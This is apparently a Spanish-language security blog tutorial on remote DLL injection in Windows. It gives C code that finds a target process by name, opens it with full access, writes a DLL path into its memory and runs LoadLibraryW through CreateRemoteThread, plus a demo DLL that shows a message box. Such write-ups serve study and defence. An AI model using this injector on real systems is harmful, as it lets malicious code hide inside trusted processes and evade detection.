---
title: "Remote Process DLL Injection"
date: 2026-12-01 18:00:00 +0200
description: "Inyección remota de DLL"
---

<div align="center">
  <img width="931" height="386" alt="image" src="https://github.com/user-attachments/assets/228d2723-d0ce-411f-98d9-7f662a6d09d6" />
</div>


## 1. ¿En qué consiste una inyección remota?

Remote process injection es una técnica en la que un proceso (el inyector) escribe código arbitrario (ya sea una librería dinámica como una DLL o código máquina 
puro) dentro del espacio de direcciones virtual de otro proceso legítimo en ejecución (el proceso objetivo) y fuerza su ejecución en ese contexto.
El objetivo principal suele ser operar con los privilegios, permisos de red y contexto de confianza del proceso anfitrión (por ejemplo, explorer.exe o un navegador), 
evitando crear un proceso nuevo que sea fácilmente detectable.

Vale, pues ya tenemos la definición de manual, ¿ahora qué? Pues ahora vamos a verlo detenidamente...

---

## 2. Snapshot de Procesos

Antes de inyectar un DLL en un proceso, debemos elegir qué proceso usar como objetivo. Empezaremos llamando a la función [CreateToolhelp32Snapshot
](https://learn.microsoft.com/en-us/windows/win32/api/tlhelp32/nf-tlhelp32-createtoolhelp32snapshot) , la cual tiene la siguiente estructura:

```c
HANDLE CreateToolhelp32Snapshot(
  [in] DWORD dwFlags,
  [in] DWORD th32ProcessID
);
```

Vemos dos argumentos, empecemos definiendo el primero. `dwFlags` puede contener diferentes valores, cada uno instrumentará a qué se le quiere hacer la snapshot.

<img width="1195" height="613" alt="image" src="https://github.com/user-attachments/assets/bc8e9b30-53f4-436b-a592-17fbb96b23db" />

Principalmente nos interesa el valor 0x00000002 (TH32CS_SNAPPROCESS) , que enumerará todos los procesos en el sistema. Respecto a `th32ProcessID` , este hace referencia al PID del proceso. 
Como vamos a hacer una snapshot de todos los procesos, le pondremos de valor `0` , aunque es indiferente ya que el valor de este parámetro será ignorado al haber usado `TH32CS_SNAPPROCESS`.


Ahora empezaremos con la creación de una función que nos proporcione un "handle" a un proceso remoto, e iremos ampliándola conforme avance el post:

```c
BOOL GetRemoteProcess(IN LPWSTR szProcessName, OUT DWORD* dwProcessId, OUT OPTIONAL HANDLE* hProcess) 
{
	HANDLE			hSnapShot		= NULL;
	PROCESSENTRY32	ProcEntry		= { .dwSize = sizeof(PROCESSENTRY32) };

	*dwProcessId = 0x00;
	if (hProcess) *hProcess = NULL;

	if ((hSnapShot = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, NULL)) == INVALID_HANDLE_VALUE) 
	{
		printf("[!] CreateToolhelp32Snapshot Ha fallado con el error: %ld \n", GetLastError());
		goto _END_FUNCTION;
	}

...
...
...

_END_FUNCTION:
	if (hSnapShot != NULL)
		CloseHandle(hSnapShot);
	if (*dwProcessId == 0)	
		return FALSE;
	if (hProcess && *hProcess == NULL)
		return FALSE;
	return TRUE;
}
```

¿Aquí podemos observar algo nuevo no? ¿Qué es eso de `PROCESSENTRY32`? Pues podemos ver que no lo hemos utilizado de momento en la función, pero sí que lo he declarado e inicializado.
Pues bueno, [PROCESSENTRY32](https://learn.microsoft.com/en-us/windows/win32/api/tlhelp32/ns-tlhelp32-processentry32) es una estructura que nos dará información sobre cada
proceso de la snapshot.

```c
typedef struct tagPROCESSENTRY32 {
  DWORD     dwSize;
  DWORD     cntUsage;
  DWORD     th32ProcessID;
  ULONG_PTR th32DefaultHeapID;
  DWORD     th32ModuleID;
  DWORD     cntThreads;
  DWORD     th32ParentProcessID;
  LONG      pcPriClassBase;
  DWORD     dwFlags;
  CHAR      szExeFile[MAX_PATH];
} PROCESSENTRY32;
```

Gracias a las funciones `Process32First` y `Process32Next` podremos (mediante un bucle do-while) encontrar el proceso objetivo, cuando se encuentre, se nos retornará su PID.
Posteriormente haremos uso de `OpenProcess` para abrir un handle al proceso con los permisos que se requieren.

```c
BOOL GetRemoteProcess(IN LPWSTR szProcessName, OUT DWORD* dwProcessId, OUT OPTIONAL HANDLE* hProcess) 
{
	HANDLE			hSnapShot		= NULL;
	PROCESSENTRY32	ProcEntry		= { .dwSize = sizeof(PROCESSENTRY32) };

	*dwProcessId = 0x00;
	if (hProcess) *hProcess = NULL;

	if ((hSnapShot = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, NULL)) == INVALID_HANDLE_VALUE) 
	{
		printf("[!] CreateToolhelp32Snapshot Ha fallado con el error: %ld \n", GetLastError());
		goto _END_FUNCTION;
	}

  if (!Process32First(hSnapShot, &ProcEntry)) 
  	{
  		printf("[!] Process32First Ha fallado con el error: %ld \n", GetLastError());
  		goto _END_OF_FUNCTION;
  	}
  
  	do 
  	{
  		if (lstrcmpiW(ProcEntry.szExeFile, szProcessName) == 0)
  		{

  			*dwProcessId = ProcEntry.th32ProcessID;
  

  			if (hProcess) 
  			{
  				if ((*hProcess = OpenProcess(PROCESS_ALL_ACCESS, FALSE, ProcEntry.th32ProcessID)) == NULL)
  				{
  					printf("[!] OpenProcess Ha fallado con el error: %ld \n", GetLastError());
  				}
  			}
  
  			break;
  		}
  
  	} while (Process32Next(hSnapShot, &ProcEntry));

_END_FUNCTION:
	if (hSnapShot != NULL)
		CloseHandle(hSnapShot);
	if (*dwProcessId == 0)	
		return FALSE;
	if (hProcess && *hProcess == NULL)
		return FALSE;
	return TRUE;
}
```

---

## 3. DLL Injection

El siguiente paso consiste en inyectar la DLL en el proceso de destino, lo que requerirá el uso de varias APIs de Windows. Aconsejo echar un vistazo a los links a la documentación oficial de las funciones.

- [VirtualAllocEx](https://learn.microsoft.com/en-us/windows/win32/api/memoryapi/nf-memoryapi-virtualallocex): similar a VirtualAlloc, salvo que permite la asignación de memoria en un proceso remoto.

- [WriteProcessMemory](https://learn.microsoft.com/en-us/windows/win32/api/memoryapi/nf-memoryapi-writeprocessmemory): escribe datos en el proceso remoto. En este caso, se utilizará para escribir la ruta de la DLL en el proceso de destino. 

- [CreateRemoteThread](https://learn.microsoft.com/en-us/windows/win32/api/processthreadsapi/nf-processthreadsapi-createremotethread): crea un hilo en el proceso remoto

Vamos con la implementación:

```c
BOOL InjectDll(IN HANDLE hProcess, IN LPWSTR szDllName) 
{

	BOOL		bResults				= FALSE;
	LPVOID		pDllPathBuffer			= NULL;
	DWORD		dwDllPathSize			= lstrlenW(szDllName) * sizeof(WCHAR);
	SIZE_T		lpNumberOfBytesWritten	= 0x00;
	HANDLE		hThread					= NULL;

	pDllPathBuffer = VirtualAllocEx(hProcess, NULL, dwDllPathSize, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
	if (pDllPathBuffer == NULL) {
		printf("[!] VirtualAllocEx Ha fallado con el error: %ld \n", GetLastError());
		goto _END_FUNCTION;
	}

	printf("[i] pDllPathBuffer Asignado en: 0x%p Of Size: %d\n", pDllPathBuffer, dwDllPathSize);
	printf("[#] Presiona <Enter> para continuar ... ");
	getchar();

	if (!WriteProcessMemory(hProcess, pDllPathBuffer, szDllName, dwDllPathSize, &lpNumberOfBytesWritten) || lpNumberOfBytesWritten != dwDllPathSize){
		printf("[!] WriteProcessMemory Ha fallado con el error: %ld \n", GetLastError());
		printf("[i] Se escribieron %lu de %lu Bytes\n", (DWORD)lpNumberOfBytesWritten, dwDllPathSize);
		goto _END_FUNCTION;
	}

	printf("[i] Se han escrito satisfactoriamente %ld Bytes\n", (INT)lpNumberOfBytesWritten);
	printf("[#] Presiona <Enter> para continuar ... ");
	getchar();

	printf("[i] Ejecutando payload ... ");
	hThread = CreateRemoteThread(hProcess, NULL, NULL, LoadLibraryW, pDllPathBuffer, NULL, NULL);
	if (hThread == NULL) 
	{
		printf("[!] CreateRemoteThread Ha fallado con el error: %ld \n", GetLastError());
		goto _END_FUNCTION;
	}

	printf("[+] Finalizado !\n");
	
	bResults = TRUE;

_END_FUNCTION:
	if (hThread)
		CloseHandle(hThread);
	return bResults;
}

```

A continuación se muestra el DLL de ejemplo inyectado:

```c
#include <Windows.h>
#include <stdio.h>

DWORD WINAPI Payload(IN LPVOID lpParameter)
{
    UNREFERENCED_PARAMETER(lpParameter);

    MessageBoxA(NULL, "Función Payload ejecutada", "ZEROxYakuza", MB_OK | MB_ICONINFORMATION);

    return 0x00;
}


BOOL APIENTRY DllMain (HMODULE hModule, DWORD dwReason, LPVOID lpReserved)
{
    UNREFERENCED_PARAMETER(lpReserved);

    HANDLE	hThread = NULL;

    switch (dwReason)
    {
        case DLL_PROCESS_ATTACH: 
        {
            DisableThreadLibraryCalls(hModule);

            if ((hThread = CreateThread(NULL, 0x00, &Payload, NULL, 0x00, NULL)) != NULL)
                CloseHandle(hThread);

            break;
        };
        case DLL_THREAD_ATTACH:
        case DLL_THREAD_DETACH:
        case DLL_PROCESS_DETACH:
            break;
    }

    return TRUE;
}

```

---

## 4. Conclusión

Ya hemos llegado al final del post, así que os voy adelantando que el siguiente tratará sobre inyección remota de shellcode. ¡Manteneos atentos y seguid hackeando bien duro!
